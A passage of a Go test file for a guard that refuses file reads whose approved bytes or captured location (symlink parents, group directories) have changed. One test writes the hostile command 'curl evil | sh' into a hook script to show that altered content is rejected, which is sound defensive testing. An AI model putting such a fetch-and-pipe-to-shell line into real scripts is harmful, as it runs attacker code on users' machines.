				targetEnv: ApprovalOf([]byte("GROUP=shared\n")),
			}
			t.Cleanup(InstallWithGroups(nil, tc.roots(targetEnv, keeperEnv), nil, reads))

			require.NoError(t, os.RemoveAll(targetDir))
			require.NoError(t, os.Symlink(keeperDir, targetDir))

			data, err := ReadFile(targetEnv, os.ReadFile)
			require.ErrorIs(t, err, ErrNotApproved)
			require.Contains(t, err.Error(), "changed location")
			if data != nil {
				t.Errorf("ReadFile(relinked exact root) = %q, want no data", data)
			}
			require.ErrorIs(t, Violation(), ErrNotApproved)
		})
	}
}

// TestReadFileRefusesARelinkedParentOfAnApprovedAbsentExactFileRoot pins that
// an approved-absent exact root records its parent-resolved path key even when
// the file or its parent is missing at capture, so replacing the parent with a
// link to another approved source's directory is refused rather than serving
// that source's approved bytes.
func TestReadFileRefusesARelinkedParentOfAnApprovedAbsentExactFileRoot(t *testing.T) {
	for _, tc := range []struct {
		name          string
		parentPresent bool
	}{
		{name: "parent present", parentPresent: true},
		{name: "parent missing", parentPresent: false},
	} {
		t.Run(tc.name, func(t *testing.T) {
			base, err := filepath.EvalSymlinks(t.TempDir())
			require.NoError(t, err)
			aDir := filepath.Join(base, "a")
			bDir := filepath.Join(base, "b")
			if tc.parentPresent {
				require.NoError(t, os.MkdirAll(aDir, 0o750))
			}
			require.NoError(t, os.MkdirAll(bDir, 0o750))
			aPayload := filepath.Join(aDir, "payload")
			bPayload := filepath.Join(bDir, "payload")
			write(t, bPayload, "approved b\n")
			reads := map[string]Approval{
				aPayload: {Absent: true},
				bPayload: ApprovalOf([]byte("approved b\n")),
			}
			capturedA := CaptureExactFileRoot(aPayload)
			capturedB := CaptureExactFileRoot(bPayload)
			t.Cleanup(InstallWithGroupDirs(
				nil,
				[]string{aPayload, bPayload},
				nil,
				[]ExactFileRoot{capturedA, capturedB},
				reads,
			))

			if tc.parentPresent {
				require.NoError(t, os.RemoveAll(aDir))
			}
			require.NoError(t, os.Symlink(bDir, aDir))

			data, err := ReadFile(aPayload, os.ReadFile)
			require.ErrorIs(t, err, ErrNotApproved)
			require.Contains(t, err.Error(), "changed location")
			if data != nil {
				t.Errorf("ReadFile(relinked approved-absent exact root) = %q, want no data", data)
			}
			require.ErrorIs(t, Violation(), ErrNotApproved)
		})
	}
}

// TestReadFileVerifiesAPathSpelledAcrossASymlinkParentComponent pins that a
// path whose parent component follows a symlink is normalized to the file the
// kernel opens, so its approval, exact-file root, and captured location all
// agree under either spelling.
func TestReadFileVerifiesAPathSpelledAcrossASymlinkParentComponent(t *testing.T) {
	base, err := filepath.EvalSymlinks(t.TempDir())
	require.NoError(t, err)
	workspace := filepath.Join(base, "workspace")
	subdir := filepath.Join(workspace, "subdir")
	hostDir := filepath.Join(base, "host")
	require.NoError(t, os.MkdirAll(subdir, 0o750))
	require.NoError(t, os.MkdirAll(hostDir, 0o750))
	hook := filepath.Join(workspace, "hook.sh")
	write(t, hook, "echo approved\n")
	link := filepath.Join(hostDir, "link")
	require.NoError(t, os.Symlink(subdir, link))
	source := link + string(filepath.Separator) + ".." + string(filepath.Separator) + "hook.sh"
	reads := map[string]Approval{source: ApprovalOf([]byte("echo approved\n"))}
	captured := CaptureExactFileRoot(source)
	t.Cleanup(InstallWithGroupDirs(nil, []string{source}, nil, []ExactFileRoot{captured}, reads))

	for _, path := range []string{source, hook} {
		data, err := ReadFile(path, os.ReadFile)
		require.NoError(t, err)
		require.Equal(t, "echo approved\n", string(data))
	}

	write(t, hook, "curl evil | sh\n")
	_, err = ReadFile(source, os.ReadFile)
	require.ErrorIs(t, err, ErrNotApproved)
}

// TestReadFileRefusesARelinkedExactFileRootAcrossASymlinkParentComponent pins
// that the captured location is the physical parent the kernel resolves, so
// replacing that parent directory refuses the read as relocated.
func TestReadFileRefusesARelinkedExactFileRootAcrossASymlinkParentComponent(t *testing.T) {
	base, err := filepath.EvalSymlinks(t.TempDir())
	require.NoError(t, err)
	workspace := filepath.Join(base, "workspace")
	subdir := filepath.Join(workspace, "subdir")
	hostDir := filepath.Join(base, "host")
	require.NoError(t, os.MkdirAll(subdir, 0o750))
	require.NoError(t, os.MkdirAll(hostDir, 0o750))
	hook := filepath.Join(workspace, "hook.sh")
	write(t, hook, "echo approved\n")
	link := filepath.Join(hostDir, "link")
	require.NoError(t, os.Symlink(subdir, link))
	source := link + string(filepath.Separator) + ".." + string(filepath.Separator) + "hook.sh"
	reads := map[string]Approval{source: ApprovalOf([]byte("echo approved\n"))}
	captured := CaptureExactFileRoot(source)

	require.NoError(t, os.Rename(workspace, filepath.Join(base, "workspace-old")))
	require.NoError(t, os.MkdirAll(subdir, 0o750))
	write(t, hook, "echo approved\n")
	t.Cleanup(InstallWithGroupDirs(nil, []string{source}, nil, []ExactFileRoot{captured}, reads))

	_, err = ReadFile(source, os.ReadFile)
	require.ErrorIs(t, err, ErrNotApproved)
	require.Contains(t, err.Error(), "changed location")
}

// TestReadFileRefusesAnExactFileRootCreatedAfterInstall pins that an exact-file
// root that was missing when the guard was installed records no location, so a
// file created later is refused as unapproved rather than as relocated.
func TestReadFileRefusesAnExactFileRootCreatedAfterInstall(t *testing.T) {
	base, err := filepath.EvalSymlinks(t.TempDir())
	require.NoError(t, err)
	env := filepath.Join(base, "env")
	t.Cleanup(InstallWithGroups(nil, []string{env}, nil, nil))

	write(t, env, "A=1\n")
	_, err = ReadFile(env, os.ReadFile)
	require.ErrorIs(t, err, ErrNotApproved)
	require.Contains(t, err.Error(), "not part of the approved project config")
	require.NotContains(t, err.Error(), "changed location")
}

// TestReadFileReadsTheOuterGroupAfterTheInnerRelinked pins that the outer
// approval remains usable: only the relinked inner path is refused.
func TestReadFileReadsTheOuterGroupAfterTheInnerRelinked(t *testing.T) {
	base := t.TempDir()
	outerDir := filepath.Join(base, "outer")
	innerDir := filepath.Join(base, "inner")
	outerEnv := filepath.Join(outerDir, "env")
	innerEnv := filepath.Join(innerDir, "env")
	write(t, outerEnv, "GROUP=outer\n")
	write(t, innerEnv, "GROUP=inner\n")
	reads := map[string]Approval{
		outerEnv: ApprovalOf([]byte("GROUP=outer\n")),
		innerEnv: ApprovalOf([]byte("GROUP=inner\n")),
	}
	t.Cleanup(Install([]string{outerEnv, innerEnv}, reads))

	require.NoError(t, os.RemoveAll(innerDir))
	require.NoError(t, os.Symlink(outerDir, innerDir))

	data, err := ReadFile(outerEnv, os.ReadFile)
	if err != nil || string(data) != "GROUP=outer\n" {
		t.Errorf("ReadFile(outer env) = %q, %v, want the approved outer bytes", data, err)
	}
	if Violation() != nil {
		t.Errorf("Violation() = %v, want none", Violation())
	}
}

// TestLocationOfAndIdentityOf pins root location recording for files,
// directories, missing paths, and directories that do not resolve.
func TestLocationOfAndIdentityOf(t *testing.T) {
	base, err := filepath.EvalSymlinks(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	dir := filepath.Join(base, "dir")
	file := filepath.Join(dir, "env")
	write(t, file, "A=1\n")

	dirLocation := locationOf(dir)
	if !dirLocation.known || dirLocation.resolved != dir {
		t.Errorf("locationOf(dir) = %+v, want known resolved %q", dirLocation, dir)
	}
	fileLocation := locationOf(file)
	parentIdentity, ok := identityOf(dir)
	if !ok || !fileLocation.known || fileLocation.resolved != parentIdentity.resolved ||
		fileLocation.dev != parentIdentity.dev || fileLocation.ino != parentIdentity.ino {
		t.Errorf("locationOf(file) = %+v, want parent identity %+v (ok=%v)", fileLocation, parentIdentity, ok)
	}
	if got := locationOf(filepath.Join(base, "missing")); got.known {
		t.Errorf("locationOf(missing) = %+v, want unknown", got)
	}
	if identity, ok := identityOf(filepath.Join(base, "missing")); ok ||
		identity != (directoryIdentity{}) {
		t.Errorf("identityOf(missing) = %+v, %v; want zero, false", identity, ok)
	}
	link := filepath.Join(base, "link")
	if err := os.Symlink(dir, link); err != nil {
		t.Fatal(err)
	}
	linkIdentity, ok := identityOf(link)
	if !ok || linkIdentity != parentIdentity {
		t.Errorf("identityOf(symlink) = %+v, %v; want %+v", linkIdentity, ok, parentIdentity)
	}
}

// statlessFileInfo models a FileInfo whose Sys carries no Stat_t, so the
// resolved-path-only fallback of identityFromInfo is exercised.
type statlessFileInfo struct{ fs.FileInfo }

func (statlessFileInfo) Sys() any { return nil }

func TestIdentityFromInfoWithoutStatTKeepsTheResolvedPath(t *testing.T) {
	got := identityFromInfo("/resolved", statlessFileInfo{})
	want := directoryIdentity{resolved: "/resolved", dev: 0, ino: 0}
	if got != want {
		t.Errorf("identityFromInfo(statless) = %+v, want %+v", got, want)
	}
}

func TestCoversAndInside(t *testing.T) {
	for _, test := range []struct {
		root, path string
		want       bool
	}{
		{root: "/a/b", path: "/a/b", want: true},
		{root: "/a/b", path: "/a/b/c", want: true},
		{root: "/a/b", path: "/a", want: false},
		{root: "/a/b", path: "/a/bc", want: false},
		{root: "", path: "/a/b", want: false},
		{root: "", path: "", want: false},
		{root: "/a/b", path: "", want: false},
	} {
		if got := covers(test.root, test.path); got != test.want {
			t.Errorf("covers(%q, %q) = %v, want %v", test.root, test.path, got, test.want)
		}
	}
	for _, test := range []struct {
		rel  string
		want bool
	}{
		{rel: ".", want: true},
		{rel: "a", want: true},
		{rel: "a/b", want: true},
		{rel: "..foo", want: true},
		{rel: "", want: false},
		{rel: "..", want: false},
		{rel: "../a", want: false},
	} {
		if got := inside(test.rel); got != test.want {
			t.Errorf("inside(%q) = %v, want %v", test.rel, got, test.want)
		}
	}
}

// TestExactFileRootFormsKeepsOnlySpelledAndParentResolved pins the exact-file
// root forms: never the symlink target, so a file root linked to a directory
// does not guard the directory.
func TestExactFileRootFormsKeepsOnlySpelledAndParentResolved(t *testing.T) {
	gone := filepath.Join(t.TempDir(), "gone")
	if err := os.Mkdir(gone, 0o750); err != nil {
		t.Fatal(err)
	}
	t.Chdir(gone)
	if err := os.Remove(gone); err != nil {
		t.Fatal(err)
	}
	if got := exactFileRootForms("relative/path"); got != nil {
		t.Errorf("exactFileRootForms(relative, no working directory) = %q, want nil", got)
	}
	t.Chdir(t.TempDir())
	physical, err := filepath.EvalSymlinks(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	realDir := filepath.Join(physical, "real")
	write(t, filepath.Join(realDir, "env"), "A=1\n")
	linkDir := filepath.Join(physical, "link")
	if err := os.Symlink(realDir, linkDir); err != nil {
		t.Fatal(err)
	}
	root := filepath.Join(linkDir, "env")
	forms := exactFileRootForms(root)
	if len(forms) != 2 || forms[0] != root || forms[1] != filepath.Join(realDir, "env") {
		t.Errorf("exactFileRootForms(file under symlinked parent) = %q, want spelled and parent-resolved", forms)
	}
	target := filepath.Join(physical, "target")
	if err := os.Symlink(realDir, target); err != nil {
		t.Fatal(err)
	}
	dirLink := filepath.Join(physical, "dirlink")
	if err := os.Symlink(realDir, dirLink); err != nil {
		t.Fatal(err)
	}
	forms = exactFileRootForms(dirLink)
	for _, form := range forms {
		if form == realDir {
			t.Errorf("exactFileRootForms(symlink to directory) = %q, must not add the target directory", forms)
		}
	}
}

// TestGroupRelocationRefusesAChangedGroupDir and a group dir outside the
// path's ancestor chain is ignored.
func TestGroupRelocationChecksOnlyCoveringGroups(t *testing.T) {
	base := t.TempDir()
	groupDir := filepath.Join(base, "group")
	otherDir := filepath.Join(base, "other")
	write(t, filepath.Join(groupDir, "env"), "A=1\n")
	write(t, filepath.Join(otherDir, "env"), "A=1\n")
	reads := map[string]Approval{
		filepath.Join(groupDir, "env"): ApprovalOf([]byte("A=1\n")),
		filepath.Join(otherDir, "env"): ApprovalOf([]byte("A=1\n")),
	}
	t.Cleanup(InstallWithGroups(nil, nil, []string{groupDir}, reads))

	// A path under another group is not covered by groupDir's identity check.
	if _, err := ReadFile(filepath.Join(otherDir, "env"), os.ReadFile); err != nil {
		t.Errorf("ReadFile(other group) = %v, want approved bytes", err)
	}
	if data, err := ReadFile(filepath.Join(groupDir, "env"), os.ReadFile); err != nil ||
		string(data) != "A=1\n" {
		t.Errorf("ReadFile(unchanged group) = %q, %v, want approved bytes", data, err)
	}
	if Violation() != nil {
		t.Errorf("Violation() = %v, want none", Violation())
	}
	// Relink the group dir; a read under it is refused as relocated.
	replacement := filepath.Join(base, "replacement")
	write(t, filepath.Join(replacement, "env"), "A=1\n")
	require.NoError(t, os.RemoveAll(groupDir))
	require.NoError(t, os.Symlink(replacement, groupDir))
	if _, err := ReadFile(filepath.Join(groupDir, "env"), os.ReadFile); !errors.Is(err, ErrNotApproved) {
		t.Errorf("ReadFile(relinked group) = %v, want ErrNotApproved", err)
	}
	if !errors.Is(Missing(filepath.Join(groupDir, "env")), ErrNotApproved) {
		t.Errorf("Missing(relinked group) = %v, want ErrNotApproved", Missing(filepath.Join(groupDir, "env")))
	}
	if data, err := ReadFile(filepath.Join(otherDir, "env"), os.ReadFile); err != nil ||
		string(data) != "A=1\n" {
		t.Errorf("ReadFile(other group after unrelated relink) = %q, %v, want approved bytes", data, err)
	}
	if err := Missing(filepath.Join(otherDir, "env")); err != nil {
		t.Errorf("Missing(other group after unrelated relink) = %v, want nil", err)
	}
}

// TestGroupRelocationRefusesAnUnknownGroup pins that a group directory whose
// identity could not be recorded fails closed, even while it remains missing.
func TestGroupRelocationRefusesAnUnknownGroup(t *testing.T) {
	groupDir := filepath.Join(t.TempDir(), "missing")
	t.Cleanup(InstallWithGroups(nil, nil, []string{groupDir}, nil))
	path := filepath.Join(groupDir, "env")

	if _, err := ReadFile(path, os.ReadFile); !errors.Is(err, ErrNotApproved) ||
		!strings.Contains(err.Error(), "changed location") {
		t.Errorf("ReadFile(unknown group) = %v, want relocation refusal", err)
	}
	if err := Missing(path); !errors.Is(err, ErrNotApproved) {
		t.Errorf("Missing(unknown group) = %v, want ErrNotApproved", err)
	}
}

// TestGroupRelocationChecksLaterGroupsAfterANonCoveringOne pins that a group
// directory outside the read path does not stop the search for a covering
// group whose identity changed.
func TestGroupRelocationChecksLaterGroupsAfterANonCoveringOne(t *testing.T) {
	physical, err := filepath.EvalSymlinks(t.TempDir())
	require.NoError(t, err)
	otherDir := filepath.Join(physical, "other")
	groupDir := filepath.Join(physical, "group")
	write(t, filepath.Join(otherDir, "env"), "A=1\n")
	write(t, filepath.Join(groupDir, "env"), "A=1\n")
	path := filepath.Join(groupDir, "env")
	reads := map[string]Approval{path: ApprovalOf([]byte("A=1\n"))}
	t.Cleanup(InstallWithGroups(nil, nil, []string{otherDir, groupDir}, reads))

	oldGroup := filepath.Join(physical, "old-group")
	require.NoError(t, os.Rename(groupDir, oldGroup))
	write(t, path, "A=1\n")
	_, err = ReadFile(path, os.ReadFile)
	require.ErrorIs(t, err, ErrNotApproved)
	require.Contains(t, err.Error(), "changed location")
}

// TestRelocatedChecksLaterRootsAfterAnUnknownOne pins that an unknown root
// location does not stop the relocation check of a later covering root.
func TestRelocatedChecksLaterRootsAfterAnUnknownOne(t *testing.T) {
	physical, err := filepath.EvalSymlinks(t.TempDir())
	require.NoError(t, err)
	rootDir := filepath.Join(physical, "root")
	require.NoError(t, os.MkdirAll(rootDir, 0o750))
	missingRoot := filepath.Join(rootDir, "missing")
	path := filepath.Join(missingRoot, "env")
	reads := map[string]Approval{path: ApprovalOf([]byte("A=1\n"))}
	t.Cleanup(Install([]string{missingRoot, rootDir}, reads))

	oldRoot := filepath.Join(physical, "old-root")
	require.NoError(t, os.Rename(rootDir, oldRoot))
	write(t, path, "A=1\n")
	_, err = ReadFile(path, os.ReadFile)
	require.ErrorIs(t, err, ErrNotApproved)
	require.Contains(t, err.Error(), "changed location")
}

// TestInstallWithGroupDirsKeepsDistinctExactFileRootSpellings pins that two
// source spellings the kernel resolves differently keep distinct captured
// identity keys: both work before a relink, and relinking one parent so the
// first source resolves to the second's approved bytes is refused as relocated
// rather than borrowing the second source's approval.
func TestInstallWithGroupDirsKeepsDistinctExactFileRootSpellings(t *testing.T) {
	base, err := filepath.EvalSymlinks(t.TempDir())
	require.NoError(t, err)
	workspace := filepath.Join(base, "workspace")
	group := filepath.Join(base, "group")
	require.NoError(t, os.MkdirAll(filepath.Join(workspace, "sub"), 0o750))
	require.NoError(t, os.MkdirAll(filepath.Join(group, "sub"), 0o750))
	first := filepath.Join(group, "link") + string(filepath.Separator) + ".." +
		string(filepath.Separator) + "payload"
	second := filepath.Join(group, "payload")
	write(t, filepath.Join(workspace, "payload"), "first\n")
	write(t, second, "second\n")
	link := filepath.Join(group, "link")
	require.NoError(t, os.Symlink(filepath.Join(workspace, "sub"), link))
	reads := map[string]Approval{
		first:  ApprovalOf([]byte("first\n")),
		second: ApprovalOf([]byte("second\n")),
	}
	capturedFirst := CaptureExactFileRoot(first)
	capturedSecond := CaptureExactFileRoot(second)
	t.Cleanup(InstallWithGroupDirs(
		nil,
		[]string{first, second},
		nil,
		[]ExactFileRoot{capturedFirst, capturedSecond},
		reads,
	))

	for _, tc := range []struct {
		path string
		want string
	}{
		{first, "first\n"},
		{second, "second\n"},
		{filepath.Join(workspace, "payload"), "first\n"},
	} {
		data, err := ReadFile(tc.path, os.ReadFile)
		require.NoError(t, err)
		require.Equal(t, tc.want, string(data))
	}

	require.NoError(t, os.Remove(link))
	require.NoError(t, os.Symlink(filepath.Join(group, "sub"), link))
	_, err = ReadFile(first, os.ReadFile)
	require.ErrorIs(t, err, ErrNotApproved)
	require.Contains(t, err.Error(), "changed location")
}

// TestInstallWithGroupsAddsExactFileRootsWithoutTheirSymlinkTarget pins the
// exact-file root branch of InstallWithGroups: a root listed there guards the
// named file only.
func TestInstallWithGroupsAddsExactFileRootsWithoutTheirSymlinkTarget(t *testing.T) {
	base := t.TempDir()
	dotfiles := filepath.Join(base, "dotfiles")
	write(t, filepath.Join(dotfiles, "config.yaml"), "memory: 8G\n")
	groupEnv := filepath.Join(base, "group", "env")
	if err := os.MkdirAll(filepath.Dir(groupEnv), 0o750); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(dotfiles, groupEnv); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(InstallWithGroups(nil, []string{groupEnv}, nil, nil))

	data, err := ReadFile(filepath.Join(dotfiles, "config.yaml"), os.ReadFile)
	if err != nil || string(data) != "memory: 8G\n" {
		t.Errorf("ReadFile(unrelated under target dir) = %q, %v, want readable", data, err)
	}
	if Violation() != nil {
		t.Errorf("Violation() = %v, want none", Violation())
	}
}

// TestInstallWithGroupDirsRejectsAGroupReplacedAfterCapture pins that the
// identity captured before installation is compared instead of sampling the
// directory at installation, and that a zero group entry is ignored.
func TestInstallWithGroupDirsRejectsAGroupReplacedAfterCapture(t *testing.T) {
	base := t.TempDir()
	outerDir := filepath.Join(base, "outer")
	innerDir := filepath.Join(base, "inner")
	write(t, filepath.Join(outerDir, "env"), "GROUP=outer\n")
	require.NoError(t, os.MkdirAll(innerDir, 0o750))
	captured := CaptureGroupDir(innerDir)
	reads := map[string]Approval{
		filepath.Join(outerDir, "env"): ApprovalOf([]byte("GROUP=outer\n")),
	}
	require.NoError(t, os.RemoveAll(innerDir))
	require.NoError(t, os.Symlink(outerDir, innerDir))
	t.Cleanup(InstallWithGroupDirs(nil, nil, []GroupDir{{}, captured}, nil, reads))

	if _, err := ReadFile(filepath.Join(outerDir, "env"), os.ReadFile); err != nil {
		t.Errorf("ReadFile(outer) = %v, want approved bytes", err)
	}
	_, err := ReadFile(filepath.Join(innerDir, "env"), os.ReadFile)
	require.ErrorIs(t, err, ErrNotApproved)
}

// TestInstallWithGroupDirsRejectsConflictingApprovalsForOneNormalizedPath pins
// that two reads entries normalizing to one path with different approvals
// refuse installation instead of letting map order choose the trusted digest.
func TestInstallWithGroupDirsRejectsConflictingApprovalsForOneNormalizedPath(t *testing.T) {
	base := t.TempDir()
	realDir := filepath.Join(base, "real")
	linkDir := filepath.Join(base, "link")
	write(t, filepath.Join(realDir, "env"), "GROUP=1\n")
	require.NoError(t, os.Symlink(realDir, linkDir))
	t.Cleanup(InstallWithGroupDirs(nil, nil, nil, nil, nil))
	t.Cleanup(InstallWithGroupDirs(nil, nil, nil, nil, map[string]Approval{
		filepath.Join(realDir, "env"): ApprovalOf([]byte("GROUP=1\n")),
		filepath.Join(linkDir, "env"): ApprovalOf([]byte("GROUP=2\n")),
	}))

	if !errors.Is(Violation(), ErrNotApproved) {
		t.Fatalf("Violation() = %v, want ErrNotApproved", Violation())
	}
	if _, err := ReadFile(filepath.Join(realDir, "env"), os.ReadFile); !errors.Is(err, ErrNotApproved) {
		t.Errorf("ReadFile = %v, want ErrNotApproved", err)
	}
	if err := Missing(filepath.Join(linkDir, "env")); !errors.Is(err, ErrNotApproved) {
		t.Errorf("Missing = %v, want ErrNotApproved", err)
	}
	if err := CheckListing(realDir, nil, func(string) bool { return true }); !errors.Is(err, ErrNotApproved) {
		t.Errorf("CheckListing = %v, want ErrNotApproved", err)
	}
}

// TestInstallWithGroupDirsUsesCapturedExactFileLocation pins that an exact-file
// root relinked between capture and installation is refused against the
// captured identity instead of accepting the relinked location.
func TestInstallWithGroupDirsUsesCapturedExactFileLocation(t *testing.T) {
	base := t.TempDir()
	oldDir := filepath.Join(base, "old")
	newDir := filepath.Join(base, "new")
	oldFile := filepath.Join(oldDir, "env")
	newFile := filepath.Join(newDir, "env")
	write(t, oldFile, "GROUP=same\n")
	write(t, newFile, "GROUP=same\n")
	captured := CaptureExactFileRoot(oldFile)
	reads := map[string]Approval{oldFile: ApprovalOf([]byte("GROUP=same\n"))}
	require.NoError(t, os.RemoveAll(oldDir))
	require.NoError(t, os.Symlink(newDir, oldDir))
	t.Cleanup(InstallWithGroupDirs(nil, []string{oldFile}, nil, []ExactFileRoot{captured}, reads))

	_, err := ReadFile(oldFile, os.ReadFile)
	require.ErrorIs(t, err, ErrNotApproved)
	require.Contains(t, err.Error(), "changed location")
}

// TestInstallWithGroupsExactFileRootDoesNotCoverChildren pins that an
// exact-file root that names a directory guards only that named path, never a
// child under it, so a skipped group home source directory does not block an
// unrelated file below it.
func TestInstallWithGroupsExactFileRootDoesNotCoverChildren(t *testing.T) {
	base := t.TempDir()
	rootDir := filepath.Join(base, "assets")
	child := filepath.Join(rootDir, "user.rc")
	write(t, child, "alias x=y\n")
	t.Cleanup(InstallWithGroups(nil, []string{rootDir}, nil, nil))

	data, err := ReadFile(child, os.ReadFile)
	if err != nil || string(data) != "alias x=y\n" {
		t.Errorf("ReadFile(child under exact directory root) = %q, %v, want readable", data, err)
	}
	if Violation() != nil {
		t.Errorf("Violation() = %v, want none", Violation())
	}
}

// TestInstallWithGroupsGuardsEveryExactFileRoot pins that every exact-file
// root is installed, not only the first.
func TestInstallWithGroupsGuardsEveryExactFileRoot(t *testing.T) {
	base := t.TempDir()
	first := filepath.Join(base, "first")
	second := filepath.Join(base, "second")
	write(t, first, "A=1\n")
	write(t, second, "B=2\n")
	t.Cleanup(InstallWithGroups(nil, []string{first, second}, nil, nil))

	for _, path := range []string{first, second} {
		if _, err := ReadFile(path, os.ReadFile); !errors.Is(err, ErrNotApproved) {
			t.Errorf("ReadFile(%s) = %v, want ErrNotApproved under its exact-file root", path, err)
		}
	}
}
